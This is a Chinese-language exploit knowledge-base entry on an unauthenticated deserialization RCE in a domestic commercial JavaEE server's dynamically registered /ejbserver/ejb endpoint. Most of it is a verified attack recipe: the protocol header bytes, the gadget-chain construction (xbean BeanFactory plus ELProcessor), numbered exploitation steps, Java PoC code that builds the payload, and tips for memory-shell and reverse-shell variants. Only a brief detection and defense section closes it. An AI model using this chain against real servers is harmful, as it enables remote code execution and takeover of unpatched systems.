---
id: web-java-component-appserver-ejb-oejp-deserialization-xbean-elprocessor-rce
title: 某国产商用 JavaEE 应用服务器 /ejbserver/ejb 动态注册 EJB 端点：OEJP 协议头后 ServerMetaData 与 EJBRequest.readExternal 两次原生反序列化，xbean BeanFactory+ELProcessor 链绕过默认黑名单 RCE
type: scenario
domain: web
path: web/java/component
technique: ejb-oejp-deserialization-xbean-elprocessor-rce
tags:
- java
- javaee
- middleware
- ejb
- oejp
- deserialization
- xbean
- elprocessor
- blacklist-bypass
- rce
- memory-shell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1550
  verified_at: '2026-12-25T20:47:56+08:00'
  notes: 已对照原文与截图核对：动态注册 ejbserver Context、OEJP 协议头、ServerMetaData/EJBRequest 两处 readExternal 反序列化、默认黑名单与 xbean BeanFactory+ELProcessor 链均一致；原文未给受影响版本区间，affected_versions 留空；5100/8088 双入口为原文实测。
url: /docs/web/java/component/web-java-component-appserver-ejb-oejp-deserialization-xbean-elprocessor-rce/
draft: false
kb_aliases:
- EJB 反序列化
- OEJP 反序列化
- OEJP/0.0
- /ejbserver/ejb
- ejbserver 动态注册 Context
- EJB 请求协议反序列化
- xbean-naming BeanFactory ELProcessor 链
- WritableContext ReadOnlyBinding 链
- EJB 内存马注入
- 5100 EJB 端口反序列化
---

## 一句话结论

某国产商用 JavaEE 应用服务器启动时会在默认虚拟主机 `server` 上动态注册名为 `ejbserver` 的 Context（`/ejbserver/ejb` → `ServerServlet` → `EjbDaemon`），该 EJB 协议入口不鉴权：请求体前 8 字节须匹配 `^OEJP/[0-9]\.[0-9]$`（如 `OEJP/0.0`），随后 `ServerMetaData.readExternal`（先读 1 字节版本再 `readObject`）与 `EJB_REQUEST` 分支的 `EJBRequest.readExternal`（先读 1 字节再 `readObject`）各有一次原生反序列化；用 classpath 自带的 xbean-naming `ResourceRef`（`javax.el.ELProcessor` + 厂商重定位的 `BeanFactory` forceString）链经 `BadAttributeValueExpException` 包装后放进请求体即可 RCE，8088 与 5100 端口的 `/ejbserver/ejb` 等价可打。

## 原理

- **端点来源（动态注册，静态配置看不到）**：`ThanosCatalina#start` 末尾调用 `loadRemoteEjbServerApp()`：若配置里没有名为 `ejbserver`、contextRoot `/ejbserver`、vsNames `server` 的 WebApp，就找到名为 `server` 的 `StandardHost` 执行 `serverHost.addChild(new TomEERemoteWebapp())`。`TomEERemoteWebapp` 把 context name/path 设为 `/ejbserver`、绑定 `OpenEJBValve`，`initInternal()` 中 `addChild(ServerServlet)` 并 `addServletMappingDecoded("/ejb", "ServerServlet")`。因此 `tongweb.xml` 的 `<apps>` 只列了 console/heimdall/sysweb 等静态应用，而这个 Context 由启动时代码注册。
- **两个端口同一入口**：8088 的 `tong-http-listener` 与 5100 的 `ejb-server-listener` 的 `default-virtual-host` 都是 `server`，所以两个端口的 `/ejbserver/ejb` 打到同一个动态 Context（原文实测 5100 同样可打）。
- **协议与前两段读取**：`ServerServlet#service` 把 `request.getInputStream()` 交给 `EjbServer.service(in, out)` → `EjbDaemon#service(InputStream, OutputStream)`：
  1. `ProtocolMetaData.readExternal(cis)` 读 8 字节并 `init(new String(spec, "UTF-8"))`，正则 `^OEJP/[0-9]\.[0-9]$` 不符直接抛 RuntimeException（前缀写 `OEJP/0.0` 即可）；
  2. 之后 `new EjbObjectInputStream(cis)` 包装输入流，`ServerMetaData.readExternal(ois)`：`byte version = in.readByte(); this.locations = (URI[]) in.readObject();` —— 第一个 `readObject`（先写 1 个任意字节作 version 再写序列化对象；`(URI[])` 强转在 `readObject` 返回后才抛错，不影响反序列化已触发）；
  3. `requestTypeByte = ois.readByte()`，`NOP_REQUEST` 直接 return；再读一个字节，值为 `EJB_REQUEST`（0）时走 `processEjbRequest(ois, clientProtocol)` → `EjbRequestHandler#processRequest` → `req.readExternal(in)`：`int code = in.readByte(); ... this.deploymentId = (String) in.readObject();` —— 第二个 `readObject`。
- **黑名单形同虚设**：`EjbObjectInputStream` 用 `BlacklistClassResolver`，读取系统属性 `tomee.serialization.class.blacklist` / `tomee.serialization.class.whitelist`（原文环境 blacklist 为空、whitelist 为 null），实际生效黑名单只有 `org.codehaus.groovy.runtime.`、`com.tongweb.commons.collections.functors.`、`com.tongweb.xalan`、`java.lang.Process` 四条前缀。
- **gadget（xbean-naming 重定位包 + 重定位 BeanFactory）**：依赖目录 `3lib` 有 `xbean-naming-4.5.jar`，类被厂商重定位到 `com.tongweb.xbean.*`；另有与原 Tomcat `BeanFactory` 功能一致且未修复的 `com.tongweb.naming.factory.BeanFactory`。链：
  - `javax.naming.ResourceRef("javax.el.ELProcessor", ..., factory="com.tongweb.naming.factory.BeanFactory")` + `StringRefAddr("forceString", "x=eval")` + `StringRefAddr("x", EL 表达式)` → `BeanFactory.getObjectInstance` 反射把属性 `x` 映射到 `ELProcessor.eval(String)`；
  - context 用 `com.tongweb.xbean.naming.context.WritableContext`，不能直接 new（对象含 `Lock` 等不可序列化字段），须用 Unsafe 分配；其父类 `AbstractContext#getEnvironment()` 返回空 `Hashtable`，避免链上取环境 NPE；
  - 用 `ContextUtil$ReadOnlyBinding(name, ref, context)` 包装（`getObject()` 走 `NamingManager.getObjectInstance`）；外层用 `BadAttributeValueExpException` 在 `readObject` 阶段触发 `toString`。`javax.el` 与重定位后的 `BeanFactory` 都不在黑名单里。
- **为什么不能拿现成工具直接打**：厂商把依赖全部重定位并改包名（如 `com.tongweb.naming.factory.BeanFactory`、`com.tongweb.xbean.naming.*`），ysoserial/java-chains 生成物需要按新包名手改：例如 EL 表达式内存马里的 Base64 解码要从 `java.util.Base64` 换成 `com.tongweb.web.util.codec.binary.Base64.decodeBase64`。

## 触发条件

- 目标为该商用 JavaEE 应用服务器（原文复现版本 7.0.4.3；原文未给受影响区间），8088 或 5100 端口可达，且 EJB 组件/动态 `ejbserver` 注册未被移除或关闭。
- `server` 虚拟主机（`ejb-server-listener` 与 `tong-http-listener` 的默认虚拟主机）存在。
- classpath 含 xbean-naming（重定位包）与 `javax.el.ELProcessor`（JDK 自带或 EL 实现），且部署方未通过 `tomee.serialization.class.blacklist/whitelist` 覆盖默认过滤。
- 目标 JDK 允许 `BadAttributeValueExpException` 的 `readObject` 触发对象 `toString`（原文环境可行；原文未标注 JDK 版本边界）。

## 利用步骤

1. 端口确认：8088（`tong-http-listener`）与 5100（`ejb-server-listener`）默认虚拟主机均为 `server`，直接 `POST /ejbserver/ejb`（Context 由启动时动态注册，不需要静态配置里存在）。
2. 按 xbean 链构造 EL payload：`ResourceRef(ELProcessor, com.tongweb.naming.factory.BeanFactory)` + `forceString=x=eval` + `x=<EL 表达式>`；用 Unsafe 造 `WritableContext`；`ContextUtil$ReadOnlyBinding` 包装；再反射构造 `BadAttributeValueExpException` 把 `val` 设为该对象。
3. 序列化：`ObjectOutputStream` 先 `write(new byte[]{99})` 再 `writeObject(payload)`；前面拼 8 字节 `OEJP/0.0`。
4. POST 到 `http://<host>:8088/ejbserver/ejb`（或 `:5100/ejbserver/ejb`），body 为上述字节。
5. 观察命令执行（如 `Runtime.getRuntime().exec('calc')` 或反弹 shell）；内存马变体按上面的包名替换规则调整表达式。

## PoC

```java
// 1) xbean 链（依赖 xbean-naming 重定位包）
public static Object getELPayload(String code) throws Exception {
    ResourceRef ref = new ResourceRef(
            "javax.el.ELProcessor", null, null, null, true,
            "com.tongweb.naming.factory.BeanFactory", null);
    ref.add(new StringRefAddr("forceString", "x=eval"));
    ref.add(new StringRefAddr("x", code));

    Context context = (Context) UnsafeTools.getObjectByUnsafe(
            Class.forName("com.tongweb.xbean.naming.context.WritableContext"));
    // ContextUtil 位于 com.tongweb.xbean.naming.context
    return new ContextUtil.ReadOnlyBinding("bind", ref, context);
}
```

```java
// 2) 外层 BadAttributeValueExpException + OEJP 协议头（原文主流程）
Object el = getELPayload("Runtime.getRuntime().exec('calc')");
BadAttributeValueExpException payload = BadAttr.getPayload(el); // 反射设 val 字段的包装类
ByteArrayOutputStream baos = new ByteArrayOutputStream();
ObjectOutputStream oos = new ObjectOutputStream(baos);
oos.write(new byte[]{99});     // ServerMetaData.readExternal 先读的 version 字节
oos.writeObject(payload);      // 紧随其后的 readObject
byte[] head = "OEJP/0.0".getBytes();
byte[] body = concat(head, baos.toByteArray());
// POST http://127.0.0.1:8088/ejbserver/ejb（或 :5100/ejbserver/ejb）
```

原文用其自写工具类 `BadAttr.getPayload`（反射设置 `BadAttributeValueExpException.val`）与 `UnsafeTools.getObjectByUnsafe` 包装上述步骤，实测触发成功。

## 变体与关联

- **端口变体**：5100（`ejb-server-listener`）与 8088（`tong-http-listener`）默认虚拟主机同为 `server`，同一 `/ejbserver/ejb` Context 双入口；常见检测工具走 8088，原文实测 5100 同样可打。
- **内存马变体**：EL 表达式内存马中 `java.util.Base64` 需替换为 `com.tongweb.web.util.codec.binary.Base64.decodeBase64`（厂商重定位），其余表达式结构不变。
- **同类 xbean 链**：Dubbo Hessian 的 `ReadOnlyBinding(Reference)` 变体（[[web-java-deser-hessian-dubbo-getinvoker-xbean2-readonlybinding-jndi-rce]]）也用 xbean-naming 的 Binding `getObject` 触发，但入口与 sink 不同；未重定位 `BeanFactory` 的 ELProcessor 路线见 [[web-java-deser-c3p0-beanfactory-el-no-egress]]。
- **边界**：部署方若设置 `tomee.serialization.class.whitelist`、扩大 blacklist、移除 xbean-naming 依赖、关闭 EJB 组件或隔离 5100 端口，则链失效；原文未给受影响版本区间与 JDK 边界。

## 检测与防御

- 检测：`POST /ejbserver/ejb` 且 body 前 8 字节为 `OEJP/`；序列化流中出现 `com.tongweb.xbean.naming`、`ContextUtil$ReadOnlyBinding`、`javax.el.ELProcessor`、`BadAttributeValueExpException` 等类名；5100/8088 出现异常大 body 或子进程创建；EJB 监听端口对外暴露。
- 防御：升级/联系厂商获取补丁；限制 5100 EJB 端口与 8088 的来源；用 `tomee.serialization.class.whitelist` 白名单或扩充 blacklist（补掉 xbean/ELProcessor 类）；移除 xbean-naming 依赖；对反序列化入口部署类过滤并置于隔离网络。
